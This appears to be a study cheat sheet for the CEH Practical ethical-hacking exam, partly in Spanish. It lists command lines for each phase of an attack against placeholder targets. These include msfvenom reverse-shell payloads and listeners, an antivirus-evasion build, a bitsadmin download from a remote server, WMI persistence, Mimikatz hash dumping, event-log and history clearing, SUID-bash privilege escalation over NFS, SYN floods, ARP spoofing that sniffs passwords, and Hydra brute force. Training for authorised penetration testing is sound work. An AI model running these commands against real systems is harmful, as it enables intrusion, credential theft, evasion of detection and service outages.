https://book.thegurusec.com/certifications/certified-ethical-hacker-practical

# Footprinting and Reconnaissance

Youtube Metadata
https://mattw.io/youtube-metadata/

FTP Search
https://www.searchftps.net/

IOT Seach
https://www.shodan.io/
![image](https://github.com/Dlopez86/CEH/assets/145257362/b7d34210-e831-47e8-ad6c-cc61b482a0ce)

Site Report 
https://sitereport.netcraft.com/
![image](https://github.com/Dlopez86/CEH/assets/145257362/9d2b8f89-9d8d-4988-866a-5af9007c4de4)

https://search.censys.io/
![image](https://github.com/Dlopez86/CEH/assets/145257362/7b8d34fe-df8c-4d42-a9a8-27fca6d51484)


https://whois.domaintools.com/

![image](https://github.com/Dlopez86/CEH/assets/145257362/f0ca5c4a-10d9-40ee-8fb7-aebf7d27c6dd)


(https://centralops.net/co/)

![image](https://github.com/Dlopez86/CEH/assets/145257362/272281df-8a8a-4bc2-8a57-7270ccebfe9c)


`billcipher`

python3 billcipher.py

![image](https://github.com/Dlopez86/CEH/assets/145257362/2e2e6e21-6045-4e64-a29a-2cc10d33fd4e)



**NSLOOKUP**
`nslookup`

set type=a and press Enter. Setting the type as “a” configures nslookup to query for the IP address of a given domain

![image](https://github.com/Dlopez86/CEH/assets/145257362/d8d34454-6085-4b2c-9241-67357f314000)

To obtain the domain's authoritative name server

`set type=cname`

![image](https://github.com/Dlopez86/CEH/assets/145257362/3ae8095d-ea29-4fc2-a9ee-186fe6841390)

to determine the IP address of the name server

`set type=a`

![image](https://github.com/Dlopez86/CEH/assets/145257362/709a1fc8-0f23-4d7b-a3a1-a1f9a9c16ebe)


**REVERSE DNS [PTR]**
`dnsrecon.py -r 205.251.242.103-205.251.242.200`

![image](https://github.com/Dlopez86/CEH/assets/145257362/557f6be3-71d1-4c84-91a2-d7a18d6df78c)


**locate the network range**

https://search.arin.net/rdap/?query=162.251.123.19

![image](https://github.com/Dlopez86/CEH/assets/145257362/2b381b85-a4f3-495b-9457-e88f98207b45)


**Find people**
https://www.peekyou.com/
![image](https://github.com/Dlopez86/CEH/assets/145257362/c74bc0f2-e627-4c5e-881b-d97ce59ba872)

Sherlock (Find social media accounts)
![image](https://github.com/Dlopez86/CEH/assets/145257362/f73b093b-d860-43be-bef3-108ef3a75866)

Searchfy

![image](https://github.com/Dlopez86/CEH/assets/145257362/4109d9b6-d130-4ca8-be23-4156e3250bb8)

![image](https://github.com/Dlopez86/CEH/assets/145257362/bd9c9e33-ec5b-4409-82c4-230405d8e620)





**gather personnel information**

![image](https://github.com/Dlopez86/CEH/assets/145257362/7717670a-deaa-43ec-a913-10b79145b96b)

`help`

![image](https://github.com/Dlopez86/CEH/assets/145257362/48551046-f8f6-4141-9b88-d3d4a780c9f3)

`marketplace install all`

`modules search`

`workspaces create MW`

`db insert domains`

`show domains`

`modules load brute`

`recon/domains-hosts/brute_hosts`

`run`

`Show hosts`

`back`

`modules load recon/domains-hosts/bing_domain_web`

`run`


**theHarvester:** 

This tool gathers emails, subdomains, hosts, employee names, open ports, and banners from different public sources such as search engines

![image](https://github.com/Dlopez86/CEH/assets/145257362/c8287998-76f5-464f-ba1e-4b77cfdf8b19)
![image](https://github.com/Dlopez86/CEH/assets/145257362/29065dcc-de2d-4b59-85f7-064958d4a8c8)


**Grecon**

![image](https://github.com/Dlopez86/CEH/assets/145257362/0ae0bafc-d0a5-42ef-83b0-b2d629e598a9)



**Photon:** 

Photon is a Python script used to crawl a given target URL to obtain information such as URLs (in-scope and out-of-scope), URLs with parameters, email, social media accounts, files, secret keys and subdomains. 

![image](https://github.com/Dlopez86/CEH/assets/145257362/557bb85f-a5b5-4344-bc72-6401499c6744)


**HTTrack**

Web Crawler Web cloner.

It allows you to download a World Wide Web site from the Internet to a local directory, building recursively all directories, getting HTML, images, and other files from the server to your computer.

![image](https://github.com/Dlopez86/CEH/assets/145257362/c4d15a23-85bc-45df-9a25-3358a6437e4e)


**WebData Extractor**

![image](https://github.com/Dlopez86/CEH/assets/145257362/0b9ce0cf-6ab2-44ce-a6ef-422fab573b4f)


**Wordlist Generate (from website)**
`cewl -d 2 -m 5 https://www.hola.com `

![image](https://github.com/Dlopez86/CEH/assets/145257362/a05bfe8d-c3ca-4af1-94df-2b6280839294)


**EMAIL TRACKING**
Email tracker pro

![image](https://github.com/Dlopez86/CEH/assets/145257362/00c445e6-c867-40fd-97e4-4d6d779e5fc4)



**PING**

Determine packet/frame size
`ping www.google.es -f -l 1500`

Determine TTL (max 255)
`ping www.google.es -i 3 `


**OSINT**

https://osintframework.com/

![image](https://github.com/Dlopez86/CEH/assets/145257362/b0850cf3-401a-42fe-98a5-cceb2da02597)



# Scanning Networks

**Discovering hosts**

`nmap -sP [Target IP Range]`  (Ping Sweep)

`nmap -sn [Target IP Range]`

`nmap -sn -PR [Target IP Range] (Scanner with ARP)`

`nmap -sn -PU [Target IP Range] (Scanner UDP)`

`nmap -sn -PE [Target IP Range] (Scanner ICMP)`

`nmap -sn -PM [Target IP Range] (Scanner ICMP block)`

`nmap -sn -PS [Target IP Range] (Scanner SYN)`

`nmap -sn -PA [Target IP Range] (Scanner ACK)`

`nmap -sn -PO [Target IP Range] (Scanner IP protocol)`

`nmap -A -T4 [Target IP Range] (Agressive)`

`nmap -sC -sV -p- -A -v -T4 [Target IP Range]` (Scripts Versions Ports and OS-SCAN)


`sx arp [Target IP Range]`

`sx tcp -p 1-65535 [Target IP Range]`

`hping3 -8 0-100 -S [Target IP Address] -V`

![image](https://github.com/Dlopez86/CEH/assets/145257362/b7bac8c7-f148-4954-b805-a16edc707565)

Advanced IP Scanner

![image](https://github.com/Dlopez86/CEH/assets/145257362/7d86a369-7f9f-48d7-a4f3-e54495905265)




**MEGAPING (Windows)**

![image](https://github.com/Dlopez86/CEH/assets/145257362/cc0f9d44-61d0-4599-b652-ec0344f0f9dd)


**OS Discovery**

FQDN
`nmap --script smb-os-discovery.nse [Target IP Range]` 

`nmap -O -T4 [Target IP Range]`


"auxiliary/scanner/smb/smb_version" 

`service postgresql start`

`msfconsole`

`Search [Module]`

`use auxiliary/scanner/smb/smb_version`

`SET RHOSTS [RANGE IP]`

`run`



**Generate Packets**

`hping3 [Target IP Address] --udp --rand-source --data 500`

`hping3 [Target IP Address] --flood `


**Colasoft Packet Builder**

![image](https://github.com/Dlopez86/CEH/assets/145257362/4b0a8b9e-3126-4bb5-9709-d7c282fb5112)



# Enumeration

**NetBIOS Enumeration**

**Windows**

`nbtstat -a [IP address of the remote machine] (Shows the netbios info of the remote machine) `

`net use (shows the netbios mounted images)`

![image](https://github.com/Dlopez86/CEH/assets/145257362/a9430f19-90b0-419b-b16b-1af24afd7eb6)



**Linux**

`nmap -sU -p 137 --script nbstat.nse [Target IP Address]`


***


**SNMP Enumeration**

`nmap -sU -p 161 [Target IP address]` (Check 161 port)

`snmp-check [Target IP Address]` (Get SNMP information with public string) (CAN GET USERS ACCOUNTS)

![image](https://github.com/Dlopez86/CEH/assets/145257362/0ba118d8-a534-4ad7-94b9-4531278152a9)

`snmpwalk -v1 -c public [target IP]`

`snmpwalk -v2c -c public [Target IP Address] `

`nmap -sU -p 161 --script=snmp-sysdescr [target IP Address]`

`nmap -sU -p 161 --script=snmp-processes [target IP Address]`

`nmap -sU -p 161 --script=snmp-win32-software [target IP Address] `

`nmap -sU -p 161 --script=snmp-interfaces [target IP Address]`



**Softperfect Network Scanner**

![image](https://github.com/Dlopez86/CEH/assets/145257362/ced32fb9-7435-45e0-a670-393f3a76881a)



**LDAP Enumeration**

ADexplorer

![image](https://github.com/Dlopez86/CEH/assets/145257362/3e977972-b0e6-4388-a537-62fad2bab5c8)


`nmap -sU -p 389 [Target IP address]`

`nmap -p 389 --script ldap-brute --script-args ldap.base='"cn=users,dc=dominio,dc=com"'` [Target IP Address] (CAN GET USER ACCOUNTS)


`ldapsearch -h [Target IP Address] -x -s base namingcontexts`

`ldapsearch -h [Target IP Address] -x -b "DC=DOMAIN,DC=com"`

`ldapsearch -x -h [Target IP Address] -b "DC=DOMAIN,DC=com" "objectclass=*"`

`ldapsearch -x -h 10.10.10.25 -b "dc=DOMAIN,dc=com" "objectclass=user" cn=user`


**Script Python** (CAN GET USER ACCOUNTS)

`python3`

`import ldap3`

`server=ldap3.Server('[Target IP Address]', get_info=ldap3.ALL,port=[Target Port])`

`connection=ldap3.Connection(server)`

`connection.bind()` 

`server.info` (CAN GET DOMAIN NAME and LDAP version)

`connection.search(search_base='DC=dominio,DC=com',search_filter='(&(objectclass=*))',search_scope='SUBTREE', attributes='*')`

`connection.entries `

`connection.search(search_base='DC=cominio,DC=com',search_filter='(&(objectclass=person))',search_scope='SUBTREE', attributes='userpassword')`

`connection.entries`



**NFS**

`nmap -p 2049 [Target IP Address]`


***

`echo "[TARGET IP" >> Target.txt`

`superenum`

***

`python3 rpc-scan.py [Target IP address] --rpc`


**DNS**

`dig ns [Target Domain]`

`dig @[[NameServer]] [[Target Domain]] axfr` (Zone Transfer)


***

`nslookup`

`set querytype=soa`

`Enter the domain name`

`ls -d [Name Server]` (Zone Transfer)


![image](https://github.com/Dlopez86/CEH/assets/145257362/b74620a1-0757-4edc-a1e8-dc3f5bf32ee6)


***

`./dnsrecon.py -d [Target domain] -z` (CAN CHECK DNSSEC) 

`nmap -T4 -p 53 --script dns-brute [Target Domain]`

rDNS

`nmap --script=broadcast-dns-service-discovery [Target Domain] ` 


`nmap --script dns-srv-enum --script-args "dns-srv-enum.domain='[Target Domain]'"`



**SMTP**

`nmap -p 25 --script=smtp-enum-users [Target IP Address]` (CAN GET USERS ACCOUNTS)

`nmap -p 25 --script=smtp-open-relay [Target IP Address]`

`nmap -p 25 --script=smtp-commands [Target IP Address]`



**SMB**

GET SMB Version enabled:
CAN GET SHARED FOLDERS:

![image](https://github.com/Dlopez86/CEH/assets/145257362/dd1cda5a-2b0c-4d6e-ab25-ebd05e5bd81d)

smbclient //[IP]/C$

Message signing feature

`nmap -p 445 -A [TARGET IP]`


**HTTP SERVER**

`nmap -p80,443 --script http-headers [TARGET IP]`


**Windows and Samba systems**

`enum4linux -a -n [Target IP Address] ` (CAN GET USER ACCOUNTS)

`enum4linux -u USER -p PASSWORD -n [Target IP Address]`

`enum4linux -u USER -p PASSWORD -U [Target IP Address]`

`enum4linux -u USER -p PASSWORD -o [Target IP Address]`

`enum4linux -u USER -p PASSWORD -G [Target IP Address]`

`enum4linux -u USER -p PASSWORD -S [Target IP Address]`


# Vulnerability Analysis

https://cwe.mitre.org/

![image](https://github.com/Dlopez86/CEH/assets/145257362/90933439-7709-488c-b322-d9b914ee18d8)


https://cve.mitre.org/index.html

![image](https://github.com/Dlopez86/CEH/assets/145257362/5eb3d438-9004-4cd9-b85b-ac2145d4cf68)


https://nvd.nist.gov/vuln-metrics/cvss#

![image](https://github.com/Dlopez86/CEH/assets/145257362/df1f0de6-ad88-474f-abdd-bca19b9a9a62)


**OpenVAS**

Pentesting --> Vulnerability Analysis --> Openvas - Greenbone --> Start Greenbone Vulnerability Manager Service

![image](https://github.com/Dlopez86/CEH/assets/145257362/ec858bc1-3846-4027-acd0-28aa08d3d98b)


**NESSUS**

![image](https://github.com/Dlopez86/CEH/assets/145257362/e3851f57-904a-4ee1-8205-e526c3eac643)


**NIKTO**

Pentesting --> Web Application Analysis --> Web Vulnerability Scanners --> nikto

`nikto -h (Target Website) -Tuning x` (Scan with all tunning options enabled)

`nikto -h (Target Website) -Cgidirs all` (CHECK ALL CGI DIRECTORIES)

`nikto -h (Target Website)` (SHOWS HOST HEADERS)


# System Hacking


`responder -I eth0` [CAPTURE SMB SHARED INFORMATION]


**Password Cracking Windows**

**L0phtCrack**

![image](https://github.com/Dlopez86/CEH/assets/145257362/af034c21-5d5e-43ae-817c-a419408357a9)


**Armitage**

`service postgresql start`

`armitage`

![image](https://github.com/Dlopez86/CEH/assets/145257362/07347480-53b1-4c82-9134-aa98b37ddae9)

![image](https://github.com/Dlopez86/CEH/assets/145257362/4d6bffaa-1f47-45bd-bcaa-5aced4da5c54)

![image](https://github.com/Dlopez86/CEH/assets/145257362/935d7276-ca55-4a5f-be20-609546e55dbd)

**Ninja Jonin **

![image](https://github.com/Dlopez86/CEH/assets/145257362/7db96918-9fb6-465a-a794-da1d21dc5785)

`list (SHOWS all connected machined)`

`connect [n] (connect to a machine)`

`change (Change to a cmd)`


**MSFVENOM**

https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/msfvenom

`msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -e x86/shikata_ga_nai -b "\x00" LHOST=[IP] LPORT=[XXXX] -f exe > Exploit.exe`


`msfconsole`

`use exploit/multi/handler`

`set payload windows/meterpreter/reverse_tcp`

`set LHOST [IP]`

`exploit -j -z`

`sessions -i 1`



**PRIVILEGE ESCALATION**

https://www.hackingarticles.in/metasploit-for-pentester-migrate/

`getsystem -t 1`

`use exploit/windows/local/bypassuac_fodhelper`

`use post/multi/recon/local_exploit_suggester`

`BeRoot.exe`


**pkexec CVE-2021-4034**

`make` (And execute)


**PERSISTENCE**

Wmi

`upload Wmi-Persistence-master [Directory on the remote machine]` 

`load powershell`

`powershell_shell`

`cd [Directory on the remote machine]`

`Import-Module ./WMI-Persistence.ps1`

`Install-Persistence -Trigger Startup -Payload "C:\Users\Administrator\Downloads\wmi.exe"`






**NFS MISCONFIGURATION**

`nmap -p2049 [IPRANGE]` (Detecta el servicio NFS)

`sudo apt-get install nfs-common`

`showmount -e [IP]` (Check if an resource is available to mount)

`sudo mount -t nfs [IP]:/home /tmp/nfs` (Monta la unidad)
 
`cp /bin/bash /tmp/nfs`

`sudo chmod +s /tmp/nfs/bash`

`./bash -p`



**Dump hashes**

`post/windows/gather/smart_hashdump`


**MIMIKATZ**

`load kiwi`

`help kiwi`

`lsa_dump_sam`

`lsa_dump_secrets`

`password_change` 

`password_change -u Admin -n [NTLM hash of Admin acquired in previous step] -P password`


**CRACKING HASHES**

john --format=NT --wordlist=wordlist.txt  hash_ntlm.txt

john --format=raw-md5 --wordlist=wordlist.txt hash.txt

https://hashes.com/en/decrypt/hash


**Limpiar huellas**

`clearev` (METASPLOIT)

`Clear_Event_Viewer_Logs.bat`

`wevtutil el` (Display a list of event logs)

`wevtutil cl [log_name]` (Clear log)

`cipher /w:[Drive or Folder or File Location]` (overwrite deleted files)


***

`export HISTSIZE=0` (Disable bash shell history)

`history -c` (Clear history)

`history -w` (Clear history of the current session)



**Ocultamiento de ficheros**

NFS Stream

`type c:\tmp\calc.exe > c:\tmp\readme.txt:calc.exe`

`mklink mailicious.exe readme.txt:calc.exe`

`dir /r` (Detect hidden files)


***

`attrib +h +s +r Test `

`attrib -s -h -r Test`


**Ocultamiento de cuentas**

`net user Test /active:yes`

`net user Test /active:yes`

`net user Test /active:no` 


**ESTEGANOGRAFÍA**

Ocultar un mensaje en un fichero de texto

snow -C -m "this is the secret message you cannot read" -p "passoword" readme.txt readme2.txt

Mostrar un mensaje oculto en un fichero de texto

snow -C -p "passoword" readme2.txt.


En imagenes (OpenStego):

https://stegonline.georgeom.net/upload 

![image](https://github.com/Dlopez86/CEH/assets/145257362/14dce647-2156-4af2-9e02-81c148b0b25c)


**COVERT CHANNEL**

`cc -o covert_tcp covert_tcp.c`


LISTENER

`./covert_tcp -dest [IP Propia] -source [IP emisor] -source_port 9999 -dest_port 8888 -server -file /message.txt`


SENDER

`./covert_tcp -dest [IP Destino] -source [IP Propia] -source_port 8888 -dest_port 9999 -file /message.txt`


![image](https://github.com/Dlopez86/CEH/assets/145257362/3f33002d-3bdd-48bf-bd0f-87aad6e91646)



**Enable, and Clear Audit Policies using Auditpol**

`auditpol /get /category:*` (GET ALL POLICIES)

`auditpol /set /category:"system","account logon" /success:enable /failure:enable` (ENABLE AUDIT POLICIES)

`auditpol /clear /y` (Clear audit policies)



# Malware Threats

**Crypters**

swayze cryptor

![image](https://github.com/Dlopez86/CEH/assets/145257362/0e9d41ac-f27c-4271-b274-cdc6ce2790eb)


**Malware Analysis**

HYBRID ANALYSIS

https://www.hybrid-analysis.com

![image](https://github.com/Dlopez86/CEH/assets/145257362/17971896-a270-4a8d-801d-e9303fafaee7)

**Strings Search**

`Bintext`

![image](https://github.com/Dlopez86/CEH/assets/145257362/3e829f81-7abe-4f4e-bf63-89f611f042df)


**Packaging and Obfuscation Methods using PEid**

`PEiD.exe`

![image](https://github.com/Dlopez86/CEH/assets/145257362/b1488fbf-ae56-4ce7-add9-fb3f7c95d640)

![image](https://github.com/Dlopez86/CEH/assets/145257362/f516b2ac-db2e-4474-81f7-50ba5726e6c0)

![image](https://github.com/Dlopez86/CEH/assets/145257362/6a0b63b4-e08c-4bd3-aa81-e786f2365bf8)


`DIE.exe (Detect It Easy)`

Entropy

![image](https://github.com/Dlopez86/CEH/assets/145257362/015bb867-5b8e-4e4b-ae15-753c297a6da6)

![image](https://github.com/Dlopez86/CEH/assets/145257362/231bb336-f087-4ad6-9a7f-32cf1e6399b3)


`PE Explorer`

![image](https://github.com/Dlopez86/CEH/assets/145257362/a8092ae1-982b-40fb-9c5f-e845dce81ef6)


`Dependency Walker`

![image](https://github.com/Dlopez86/CEH/assets/145257362/45701d3c-9a63-4a89-88a5-7ea43a25b405)


`IDA Debugger`

![image](https://github.com/Dlopez86/CEH/assets/145257362/543cc7c5-17ac-4cd6-a77b-7b9bcbeebb6e)


`GHIDRA`

C:\Program Files\jdk-17.0.2+8

![image](https://github.com/Dlopez86/CEH/assets/145257362/9e924ee4-9859-4e6c-808f-f9d7817ce776)

![image](https://github.com/Dlopez86/CEH/assets/145257362/22ef6ca4-ec9d-46d6-98ad-464973cc1bfb)


`TCPVIEW && CURPORTS`

![image](https://github.com/Dlopez86/CEH/assets/145257362/22423abb-a77c-4fed-b486-88d6d7790473)

![image](https://github.com/Dlopez86/CEH/assets/145257362/7f6a8b55-c625-4a14-8c52-07d06bef9de4)


`DNS Query Sniffer`

![image](https://github.com/Dlopez86/CEH/assets/145257362/fb2cbfce-7e06-46f4-a6e5-0ee39d86ea4d)


`PROCESS MONITOR`

![image](https://github.com/Dlopez86/CEH/assets/145257362/c3e30909-43c9-478e-859f-86cf75cc7282)


`REG ORGANIZER`

![image](https://github.com/Dlopez86/CEH/assets/145257362/d4ab6884-44f6-4404-b3cd-44606330e0e1)


`SERVICE MANAGER (SRVMAN)`

![image](https://github.com/Dlopez86/CEH/assets/145257362/e033b280-70c3-4a1f-9a46-43df3f42a35a)


`WINPATROL && Autorun for the Windows`

![image](https://github.com/Dlopez86/CEH/assets/145257362/0abdd395-06c6-4b94-bde4-51adad3e77d0)

![image](https://github.com/Dlopez86/CEH/assets/145257362/376471ef-aa4d-4091-addf-c66358ec35a0)


`Mirekusoft Install Monitor tool to detect hidden and background installations`

![image](https://github.com/Dlopez86/CEH/assets/145257362/f4cb37c6-9d84-470c-b38e-f10f70226191)


`PA File Sight (Check integrity of file system)`

![image](https://github.com/Dlopez86/CEH/assets/145257362/b7efb764-5a5b-4052-8d46-b20613eba12f)


`DriverView`

![image](https://github.com/Dlopez86/CEH/assets/145257362/beeab78a-d7bf-48e7-b1b5-2b087a251fc8)


# Sniffing

**MAC Spoof**

`macof -i eth0 -n 100`

`arpspoof -i eth0 -t [IP1] [IP2]` (Informs (IP2) that the target system (IP1) has our MAC address)

`Cain & Abel`

![image](https://github.com/Dlopez86/CEH/assets/145257362/a23d0f32-b75c-484b-80af-84bccc618302)


**DETECT ARP SPOOFING AND MONITOR MODE**

Detect ARP with Wireshark expert information

![image](https://github.com/Dlopez86/CEH/assets/145257362/0112a3d4-3445-46eb-88c7-ec146a62b1e6)

Detect monitor with NMAP

`nmap --script=sniffer-detect [Target IP Address] `



**MAC Changer**

`Smac tool` (Change mac address -Windows-)

![image](https://github.com/Dlopez86/CEH/assets/145257362/28745dfc-8c7c-4c9d-9231-fd26758bb3fa)

`macchanger -a` (Set random mac address -Linux)

`macchanger -m [MAC]` (Set a specific MAC address -Linux)



**DHCP starvation**

`yersinia -I`

"h" for HELP

"F2" to set DHCP mode

"x" to show available options

"1" To start attack

"q" to Stop attack


**Wireshark**

Filters:

https://insights.profitap.com/14-powerful-wireshark-filters-to-use

Expert information 

Analize -> Expert information

![image](https://github.com/Dlopez86/CEH/assets/145257362/19b976c8-889b-4581-bd02-d1961f0a57f7)


# Social Engineering

**Web clonner and Phising**

`setoolkit` 

![image](https://github.com/Dlopez86/CEH/assets/145257362/780a540a-118d-4e76-9c9e-979b5966f9f9)


**Check URL phising:**

https://sitereport.netcraft.com/

![image](https://github.com/Dlopez86/CEH/assets/145257362/446eb31a-e7b5-4df3-870c-f0e0baeae8cc)

https://phishtank.org/

![image](https://github.com/Dlopez86/CEH/assets/145257362/6c65cafa-b0e9-498e-a4de-df54b510cff7)



# Denial of Service

**SYN FLOOD**

**Metasploit:**

`auxiliary/dos/tcp/synflood`


**hping3**

`hping3 -S (Target IP Address) -a (Spoofable IP Address) -p (PORT) --flood` [TCP MODE]

`hping3 -2 -p (PORT) --flood (Target IP Address)` [UDP MODE]

`hping3 -d 65538 -S -p 22 --flood`


**Raven-storm**

`rst`

![image](https://github.com/Dlopez86/CEH/assets/145257362/535cd14f-18b5-44b8-aee2-5a980ee64974)

`l4`

`ip [Target]`

`port [port]`

`threads [N]`

`run`


**HOIC**

![image](https://github.com/Dlopez86/CEH/assets/145257362/9bc4cd2b-a33a-40ae-958c-baf846cc4c58)


**LOIC**

![image](https://github.com/Dlopez86/CEH/assets/145257362/d32cf862-f7e0-4ff1-9b0a-40ca6e5b9526)


**ANTI DDOS GUARDIAN**

![image](https://github.com/Dlopez86/CEH/assets/145257362/ee442b28-5c03-4c4c-a33b-cbbfdb217121)



# Session Hijacking

**Zed Attack Proxy (ZAP)**

On the target Machine 

![image](https://github.com/Dlopez86/CEH/assets/145257362/0c228124-94a5-4a27-93e0-dd7baf3f00f7)

On the hacker Machine

![image](https://github.com/Dlopez86/CEH/assets/145257362/fa868a5c-20ef-47c6-896b-a241dbc64b08)


![image](https://github.com/Dlopez86/CEH/assets/145257362/d45530c4-0576-40f6-a7dd-8e3abebb7771)


![image](https://github.com/Dlopez86/CEH/assets/145257362/970c2369-373f-4958-9020-ed20993bac82)


![image](https://github.com/Dlopez86/CEH/assets/145257362/4441d7d4-1313-46b9-ab10-45baeab93654)


**HETY**

![image](https://github.com/Dlopez86/CEH/assets/145257362/f441b463-7948-4c86-b515-a063e19f1200)

![image](https://github.com/Dlopez86/CEH/assets/145257362/de914402-ba39-457c-8b25-c586e20059a7)

![image](https://github.com/Dlopez86/CEH/assets/145257362/54fb5596-5116-494e-8220-e13a86f01a9b)


**ARP Spoofing**

Bettercap

![image](https://github.com/Dlopez86/CEH/assets/145257362/0c75093d-549b-4265-8283-b99acbbdce87)

`bettercap -iface eth0 `

`help`

`net.probe on` (Detect hosts)

`net.recon on` (Read ARP Requests)

`set http.proxy.sslstrip true` (Enable SSLTRIP)

`set arp.spoof.internal true` (Enable spoofing)

`set arp.spoof.targets [IP]` (Setting the IP Target to ARP Spoof)

`http.proxy on` (Initiates http proxy)

`arp.spoof on` (Initiates ARP spoofing)

`net.sniff on` (Performing sniffing)

`set net.sniff.regexp '.password=.+' ` (Regular expression to sniff passwords)


# Evading IDS, Firewalls, and Honeypots

**NMAP Scans**

`nmap -sP [RANGE IP]` (Scans live machines)

`nmap -sI [Zombie IP] [Target IP]` (Scan using zombie machine)


**HTTP/FTP Tunneling**

HTThost

En la máquina de "Salto":

![image](https://github.com/Dlopez86/CEH/assets/145257362/4a5e60d5-c000-44f1-a72a-05f2b4760dc3)


En la máquina "cliente":

![image](https://github.com/Dlopez86/CEH/assets/145257362/1ea5276d-35d4-4eab-bca7-3294404c00f5)

![image](https://github.com/Dlopez86/CEH/assets/145257362/1081c4cf-1ff1-4d26-9d9b-729f40ebfbc7)



**Bypass Antivirus using Metasploit Templates**

`pluma /usr/share/metasploit-framework/data/templates/src/pe/exe/template.c`

Change SCSICE

`cd /usr/share/metasploit-framework/data/templates/src/pe/exe/`

`i686-w64-mingw32-gcc template.c -lws2_32 -o evasion.exe`

`msfvenom -p windows/shell_reverse_tcp lhost=[IP] lport=[PORT] -x /usr/share/metasploit-framework/data/templates/src/pe/exe/evasion.exe -f exe > /home/user/Desktop/stealth_shell.exe`


**Bypass Firewall through Windows BITSAdmin**

Set httpd server with the file to download.

Open Powershell

`bitsadmin /transfer Exploit.exe http://myserver.com/File.exe c:\File.exe`


# Hacking Web Servers

**Gather information.**

**Ghost Eye** (https://github.com/BullsEye0/ghost_eye)

Navigate to the directory of ghost_eye

`pip3 install -r requirements.txt` 

`python3 ghost_eye.py`

[+] 1. EtherApe – Graphical Network Monitor (root)
[+] 2. DNS Lookup
[+] 3. Whois Lookup
[+] 4. Nmap Port Scan
[+] 5. HTTP Header Grabber
[+] 6. Clickjacking Test - X-Frame-Options Header
[+] 7. Robots.txt Scanner
[+] 8. Cloudflare Cookie scraper
[+] 9. Link Grabber
[+] 10. IP Location Finder
[+] 11. Detecting CMS with Identified Technologies
[+] 12. Traceroute
[+] 13. Crawler target url + Robots.txt
[+] 14. Certificate Transparency log monitor

![image](https://github.com/Dlopez86/CEH/assets/145257362/b9057f33-c836-43e0-99d7-afabe2bbf530)


**UNISCAN Tool** 

![image](https://github.com/Dlopez86/CEH/assets/145257362/31d65506-bbd5-4dbc-97c5-c5d453ff3e62)

uniscan -u [URL] -d (Can get emails accounts)

![image](https://github.com/Dlopez86/CEH/assets/145257362/7a425436-0937-4850-bbc4-a6aa51eaf30c)




**HTTPRecon**

![image](https://github.com/Dlopez86/CEH/assets/145257362/d17ca64d-270d-4a97-bc8e-0afdefb37c2b)


**ID Server**

![image](https://github.com/Dlopez86/CEH/assets/145257362/3988247f-0c72-4dc3-8f34-8f7901a12881)


**Netcat and Telnet**

`nc -vv [URL] 80`

`GET / HTTP/1.0` 

(shows etag)
![image](https://github.com/Dlopez86/CEH/assets/145257362/da7a581f-85ec-430c-a936-889f203983b3)

`telnet [URL] 80`

`GET / HTTP/1.0` 


**Enumerate Web Server Information using Nmap Scripting**

`nmap -sV --script=http-enum [target website]`

`nmap --script hostmap-bfk -script-args hostmap-bfk.prefix=hostmap- [target website]`

`nmap --script http-trace -d [target website]`

`nmap -p80 --script http-waf-detect [target website]`


**Brute force with Hydra**

https://github.com/gnebbia/hydra_notes

The Hydra parameter "-d" might help you when debugging, it prints the packet contents.

HTTP Basic Authentication

`hydra -L users.txt -P words.txt www.site.com http-head /private/`

HTTP Forms

`hydra -L <users_file> -P <password_file> <url> http[s]-[post|get]-form \`
`"index.php:param1=value1&param2=value2&user=^USER^&pwd=^PASS^&paramn=valn:[F|S]=messageshowed"`

hydra -l admin -P pass.txt https://url.com https-post-form "index.php:param1=value123&user=^USER^&pass=^PASS^:S=Success!!"


HTTP Get Login Forms

`hydra -l admin -P /root/Desktop/wordlists/test.txt http://www.website.com \`
`http-get-form "/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect."`


HTTP Post Forms

`hydra 192.168.1.69 http-post-form "/w3af/bruteforce/form_login/dataReceptor.php:user=^USER^&pass=^PASS^:Bad login" \`
`-L users.txt -P pass.txt -t 10 -w 30 -o hydra-http-post-attack.txt`

SSH

`hydra -l root -M /path/to/ip/list.txt -P /path/to/passwordlist.txt ssh -t 4`


FTP

`hydra -L Usernames.txt -P Passwords.txt ftp://[IP]`

SMB

hydra -t 1 -V -f -l administrator -P /usr/share/wordlists/rockyou.txt $ip smb



# Hacking Web Applications


**Grab web technologies**

`whatweb -v [Target Web Application]`

![image](https://github.com/Dlopez86/CEH/assets/145257362/e2ba3b42-049c-41e2-8887-32adb0bbbdcd)


**ZAP** (find potencial vuln with advanced scanner)

![image](https://github.com/Dlopez86/CEH/assets/145257362/faa951d0-5bb3-4ca9-964c-cfa4a4e8287b)


**Check for load balancer**

`dig [URL]` (if shows severals IPs like the next example there is a load balancer)

![image](https://github.com/Dlopez86/CEH/assets/145257362/ec4fec65-44d4-4c82-833c-75e4f3dc2b30)

`lbd [url]`

![image](https://github.com/Dlopez86/CEH/assets/145257362/440d2d8b-d53f-4a99-90ad-8d101da2e2c2)


**Identify Web Server Directories**

`nmap -sV --script=http-enum [target domain or IP address]`

![image](https://github.com/Dlopez86/CEH/assets/145257362/aecf6321-bb9b-4f68-ac51-1a131afc0701)


`gobuster dir -u [Target Website] -w folders.txt`

![image](https://github.com/Dlopez86/CEH/assets/145257362/0ac4ac25-6066-4825-8f80-0b0ba1b4d153)


`python3 dirsearch.py -u [Target Website]`

![image](https://github.com/Dlopez86/CEH/assets/145257362/cfe538ca-b211-4b23-bc0f-de3dcdf78e1c)



**Vulnerabilities scanner**

Vega

![image](https://github.com/Dlopez86/CEH/assets/145257362/0f63efdd-48b8-4445-9a42-cc374999d083)


N-Stalker Web Application Security Scanner

![image](https://github.com/Dlopez86/CEH/assets/145257362/a25bbcf1-8bff-47ef-a4f0-f6aef6aa0559)



**ClickJacking checker**


echo "http://URL" | tee domain.txt 

`python3 clickJackPoc.py -f domain.txt `

![image](https://github.com/Dlopez86/CEH/assets/145257362/ad2b9675-67ff-46d1-9569-55d40781a086)



**Identify XSS Vulnerabilities**

`python3 pwnxss.py -u [URL]`

![image](https://github.com/Dlopez86/CEH/assets/145257362/fb744db6-94c0-4caf-999d-ed80aefc39b9)


**brute-force attack**

using Burp Suite

https://portswigger.net/support/using-burp-to-brute-force-a-login-page

![image](https://github.com/Dlopez86/CEH/assets/145257362/8dd60f90-f64a-48fb-a9d2-15d7ad849fad)

![image](https://github.com/Dlopez86/CEH/assets/145257362/9495ca13-2d3d-41f6-a5c3-9878896c613e)

![image](https://github.com/Dlopez86/CEH/assets/145257362/b4531c5b-9e85-430a-8ebf-fccd5db8af64)

